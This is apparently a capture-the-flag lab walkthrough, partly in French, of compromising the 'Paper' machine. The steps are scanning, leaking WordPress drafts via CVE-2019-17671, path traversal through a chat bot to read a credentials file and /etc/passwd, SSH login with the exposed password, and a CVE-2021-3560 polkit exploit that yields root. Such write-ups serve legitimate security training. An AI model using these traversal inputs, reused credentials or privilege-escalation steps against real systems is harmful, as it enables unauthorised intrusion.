# Paper Writeup

## Scan

```shell
$ nmap -sV -sC --reason -T4 {target_ip}

Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 16:30 +0100
Nmap scan report for 10.129.136.31
Host is up, received echo-reply ttl 63 (0.024s latency).
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE  REASON         VERSION
22/tcp  open  ssh      syn-ack ttl 63 OpenSSH 8.0 (protocol 2.0)
| ssh-hostkey: 
|   2048 10:05:ea:50:56:a6:00:cb:1c:9c:93:df:5f:83:e0:64 (RSA)
|   256 58:8c:82:1c:c6:63:2a:83:87:5c:2f:2b:4f:4d:c3:79 (ECDSA)
|_  256 31:78:af:d1:3b:c4:2e:9d:60:4e:eb:5d:03:ec:a0:22 (ED25519)
80/tcp  open  http     syn-ack ttl 63 Apache httpd 2.4.37 ((centos) OpenSSL/1.1.1k mod_fcgid/2.3.9)
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: HTTP Server Test Page powered by CentOS
|_http-generator: HTML Tidy for HTML5 for Linux version 5.7.28
|_http-server-header: Apache/2.4.37 (centos) OpenSSL/1.1.1k mod_fcgid/2.3.9
443/tcp open  ssl/http syn-ack ttl 63 Apache httpd 2.4.37 ((centos) OpenSSL/1.1.1k mod_fcgid/2.3.9)
|_ssl-date: TLS randomness does not represent time
|_http-title: HTTP Server Test Page powered by CentOS
| tls-alpn: 
|_  http/1.1
|_http-generator: HTML Tidy for HTML5 for Linux version 5.7.28
| ssl-cert: Subject: commonName=localhost.localdomain/organizationName=Unspecified/countryName=US
| Subject Alternative Name: DNS:localhost.localdomain
| Not valid before: 2021-07-03T08:52:34
|_Not valid after:  2022-07-08T10:32:34
|_http-server-header: Apache/2.4.37 (centos) OpenSSL/1.1.1k mod_fcgid/2.3.9
| http-methods: 
|_  Potentially risky methods: TRACE

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.02 seconds
```

## curl

```shell
$ curl -IL http://10.129.136.31    
HTTP/1.1 403 Forbidden
Date: Mon, 21 Dec 2026 15:40:23 GMT
Server: Apache/2.4.37 (centos) OpenSSL/1.1.1k mod_fcgid/2.3.9
X-Backend-Server: office.paper
Last-Modified: Sun, 27 Jun 2021 23:47:13 GMT
ETag: "30c0b-5c5c7fdeec240"
Accept-Ranges: bytes
Content-Length: 199691
Content-Type: text/html; charset=UTF-8
```

## host

```shell
$ echo "{target_ip} office.paper" | sudo tee -a /etc/hosts
```

## WP 
### Version
```shell
$ curl -s -X GET http://office.paper | grep '<meta name="generator"'
<meta name="generator" content="WordPress 5.2.3" />
```

### wpscan légé sans API
```shell
$ wpscan --update wpscan --url http://office.paper -e u,cb,dbe
```

### Users WP

```
prisonmike
nick
creedthoughts
```

### searchsploit
```shell
$ searchsploit wordpress 5.2.3
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ ---------------------------------
 Exploit Title                                                                                                                                                                      |  Path
------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ ---------------------------------
[SNIP]
WordPress Core 5.2.3 - Cross-Site Host Modification                                                                                                                                 | php/webapps/47361.pl
WordPress Core < 5.2.3 - Viewing Unauthenticated/Password/Private Posts                                                                                                             | multiple/webapps/47690.md

[SNIP]
```
```shell
cd htb/machine/paper/exploits && searchsploit -m multiple/webapps/47690.md
```

On peut aussi chercher via la CVE
```shell
searchsploit --cve 2019-17671
```
### CVE 2019-17671
```shell
$ cat 47690.md                 
So far we know that adding `?static=1` to a wordpress URL should leak its secret content

Here are a few ways to manipulate the returned entries:

- `order` with `asc` or `desc`
- `orderby`
- `m` with `m=YYYY`, `m=YYYYMM` or `m=YYYYMMDD` date format


In this case, simply reversing the order of the returned elements suffices and `http://wordpress.local/?static=1&order=asc` will show the secret content:                                                                    
```
```shell
$ curl -s "http://office.paper/?static=1" | trafilatura
/home/kali/.local/share/pipx/venvs/trafilatura/lib/python3.14/site-packages/urllib3/contrib/socks.py:50: DependencyWarning: SOCKS support in urllib3 requires the installation of optional dependencies: specifically, PySocks.  For more information, see https://urllib3.readthedocs.io/en/latest/advanced-usage.html#socks-proxies
  warnings.warn(
test
Micheal please remove the secret from drafts for gods sake!
Hello employees of Blunder Tiffin,
Due to the orders from higher officials, every employee who were added to this blog is removed and they are migrated to our new chat system.
So, I kindly request you all to take your discussions from the public blog to a more private chat system.
-Nick
# Warning for Michael
Michael, you have to stop putting secrets in the drafts. It is a huge security issue and you have to stop doing it. -Nick
Threat Level Midnight
A MOTION PICTURE SCREENPLAY,
WRITTEN AND DIRECTED BY
MICHAEL SCOTT
[INT:DAY]
Inside the FBI, Agent Michael Scarn sits with his feet up on his desk. His robotic butler Dwigt….
# Secret Registration URL of new Employee chat system
http://chat.office.paper/register/8qozr226AhkCHZdyY
# I am keeping this draft unpublished, as unpublished drafts cannot be accessed by outsiders. I am not that ignorant, Nick.
# Also, stop looking at my drafts. Jeez!
```

## hosts

```shell
{target_ip} office.paper chat.office.paper
```

## Rocketchat

Création d'un account `Pam`
Conversation avec `recyclops`

### recyclops

```
list
list ../
list ../hubot
[SNIP]
-rw-r--r-- 1 dwight dwight 258 Sep 16 2021 .env
[SNIP]

file ../hubot/.env
```
```
 <!=====Contents of file ../hubot/.env=====>
export ROCKETCHAT_URL='http://127.0.0.1:48320'
export ROCKETCHAT_USER=recyclops
export ROCKETCHAT_PASSWORD=Queenofblad3s!23
export ROCKETCHAT_USESSL=false
export RESPOND_TO_DM=true
export RESPOND_TO_EDITED=true
export PORT=8000
export BIND_ADDRESS=127.0.0.1
<!=====End of file ../hubot/.env=====>


file ../../../etc/passwd
```

## SSH

Users informations
```
dwight
Queenofblad3s!23
```

### flag user
```shell
ssh dwight@office.paper
[dwight@paper ~]$
[dwight@paper ~]$ cat user.txt
{user_flag}
```

### info OS / kernel

```shell
[dwight@paper ~]$ cat /etc/os-release 
NAME="CentOS Linux"
VERSION="8"
ID="centos"
ID_LIKE="rhel fedora"
VERSION_ID="8"
PLATFORM_ID="platform:el8"
PRETTY_NAME="CentOS Linux 8"
ANSI_COLOR="0;31"
CPE_NAME="cpe:/o:centos:centos:8"
HOME_URL="https://centos.org/"
BUG_REPORT_URL="https://bugs.centos.org/"
CENTOS_MANTISBT_PROJECT="CentOS-8"
CENTOS_MANTISBT_PROJECT_VERSION="8"
```
```shell
[dwight@paper ~]$ uname -r
4.18.0-348.7.1.el8_5.x86_64
```

### Droits

```shell
id
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

### Paquets

```shell
rpm -qa
```

## CVE-2021-3560

```shell
[dwight@paper ~]$ ./poc.sh 

[!] Username set as : secnigma
[!] No Custom Timing specified.
[!] Timing will be detected Automatically
[!] Force flag not set.
[!] Vulnerability checking is ENABLED!
[!] Starting Vulnerability Checks...
[!] Checking distribution...
[!] Detected Linux distribution as "centos"
[!] Checking if Accountsservice and Gnome-Control-Center is installed
[+] Accounts service and Gnome-Control-Center Installation Found!!
[!] Checking if polkit version is vulnerable
[+] Polkit version appears to be vulnerable!!
[!] Starting exploit...
[!] Inserting Username secnigma...
Error org.freedesktop.Accounts.Error.PermissionDenied: Authentication is required
[+] Inserted Username secnigma  with UID 1005!
[!] Inserting password hash...
[!] It looks like the password insertion was succesful!
[!] Try to login as the injected user using su - secnigma
[!] When prompted for password, enter your password 
[!] If the username is inserted, but the login fails; try running the exploit again.
[!] If the login was succesful,simply enter 'sudo bash' and drop into a root shell!
[dwight@paper ~]$ su - secnigma
Password: 
[secnigma@paper ~]$ sudo bash
[root@paper secnigma]# id
uid=0(root) gid=0(root) groups=0(root)
[root@paper secnigma]# ls
[root@paper secnigma]# ls -al
total 0
[root@paper secnigma]# ls -al /root
total 44
dr-xr-x---.  8 root root 4096 Dec 21 10:27 .
dr-xr-xr-x. 17 root root  244 Jan 17  2022 ..
-rw-------.  1 root root 1438 Jul  3  2021 anaconda-ks.cfg
lrwxrwxrwx.  1 root root    9 Jul  3  2021 .bash_history -> /dev/null
-rw-r--r--.  1 root root   18 Jul  3  2021 .bash_logout
-rw-r--r--.  1 root root  176 Jul  3  2021 .bash_profile
-rw-r--r--.  1 root root  233 Jul  3  2021 .bashrc
drwx------.  3 root root   19 Jul  3  2021 .cache
drwx------.  6 root root   64 Jul  3  2021 .config
-rw-r--r--.  1 root root  100 May 11  2019 .cshrc
-rw-------.  1 root root  328 Feb  1  2022 .dbshell
drwx------.  3 root root   25 Jul  3  2021 .dbus
-rw-------.  1 root root   16 Jul  3  2021 .esd_auth
-rw-r--r--.  1 root root 1593 Jul  3  2021 initial-setup-ks.cfg
-rw-------.  1 root root    0 Jul  3  2021 .mongorc.js
drwxr-xr-x.  5 root root   83 Jul  3  2021 .npm
drwxr-xr-x.  2 root root   52 Jan 13  2022 .restore
-r--------.  1 root root   33 Dec 21 10:27 root.txt
drwx------.  2 root root    6 Sep 16  2021 .ssh
-rw-r--r--.  1 root root  129 May 11  2019 .tcshrc
[root@paper secnigma]# cat /root/root.txt 
{flag_root}

```